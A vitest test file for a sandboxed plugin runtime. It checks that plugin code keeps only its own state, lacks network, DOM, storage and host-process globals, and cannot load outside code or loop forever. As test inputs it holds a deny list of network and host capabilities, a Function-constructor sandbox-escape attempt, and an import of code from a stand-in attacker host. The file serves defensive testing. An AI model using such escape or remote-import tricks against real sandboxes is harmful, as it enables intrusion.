import { describe, expect, it } from 'vitest';
import { RestrictedPluginRuntime } from './restrictedRuntime';

describe('capability-restricted plugin runtime', () => {
  it('receives JSON and maintains only its own instance state', async () => {
    const source =
      'let count = 0; export default input => ({ text: input.text, count: ++count });';
    const first = await RestrictedPluginRuntime.create(source);
    const second = await RestrictedPluginRuntime.create(source);
    try {
      expect(first.receive({ text: 'room one' })).toEqual({
        text: 'room one',
        count: 1,
      });
      expect(first.receive({ text: 'room one' })).toEqual({
        text: 'room one',
        count: 2,
      });
      expect(second.receive({ text: 'room two' })).toEqual({
        text: 'room two',
        count: 1,
      });
    } finally {
      first.dispose();
      second.dispose();
    }
  });

  it('has no browser, network, device, DOM, storage or host process capabilities', async () => {
    const names = [
      'fetch',
      'XMLHttpRequest',
      'WebSocket',
      'WebTransport',
      'RTCPeerConnection',
      'webkitRTCPeerConnection',
      'navigator',
      'document',
      'window',
      'parent',
      'top',
      'location',
      'Image',
      'Audio',
      'Video',
      'Worker',
      'SharedWorker',
      'importScripts',
      'localStorage',
      'indexedDB',
      'caches',
      'process',
      'require',
      'Deno',
      'Bun',
    ];
    const runtime = await RestrictedPluginRuntime.create(`export default () =>
      Object.fromEntries(${JSON.stringify(names)}.map(name => [name, typeof globalThis[name]]));`);
    try {
      expect(runtime.receive(null)).toEqual(
        Object.fromEntries(names.map((name) => [name, 'undefined'])),
      );
    } finally {
      runtime.dispose();
    }
  });

  it('cannot escape to browser globals using a Function constructor', async () => {
    const runtime = await RestrictedPluginRuntime.create(
      'export default () => ({}).constructor.constructor("return typeof fetch")();',
    );
    try {
      expect(runtime.receive(null)).toBe('undefined');
    } finally {
      runtime.dispose();
    }
  });

  it('rejects external imports without loading resources', async () => {
    await expect(
      RestrictedPluginRuntime.create(
        'import stolen from "https://attacker.invalid/plugin.js"; export default () => stolen;',
      ),
    ).rejects.toThrow('initialization rejected');
  });

  it('rejects asynchronous entrypoints instead of accepting an empty Promise object', async () => {
    const runtime = await RestrictedPluginRuntime.create(
      'export default async () => ({ type: "text", text: "bad" });',
    );
    expect(() => runtime.receive(null)).toThrow('execution rejected');
    expect(() => runtime.receive(null)).toThrow('disposed');
  });

  it('interrupts initialization loops before accepting a plugin', async () => {
    await expect(
      RestrictedPluginRuntime.create(
        'while (true) {} export default () => null;',
      ),
    ).rejects.toThrow('initialization rejected');
  });

  it('interrupts infinite loops and revokes the failed runtime', async () => {
    const runtime = await RestrictedPluginRuntime.create(
      'export default () => { while (true) {} };',
    );
    expect(() => runtime.receive(null)).toThrow('execution rejected');
    expect(() => runtime.receive(null)).toThrow('disposed');
  });

  it('rejects use after disposal', async () => {
    const runtime = await RestrictedPluginRuntime.create(
      'export default () => "ok";',
    );
    runtime.dispose();
    runtime.dispose();
    expect(() => runtime.receive(null)).toThrow('disposed');
  });
});
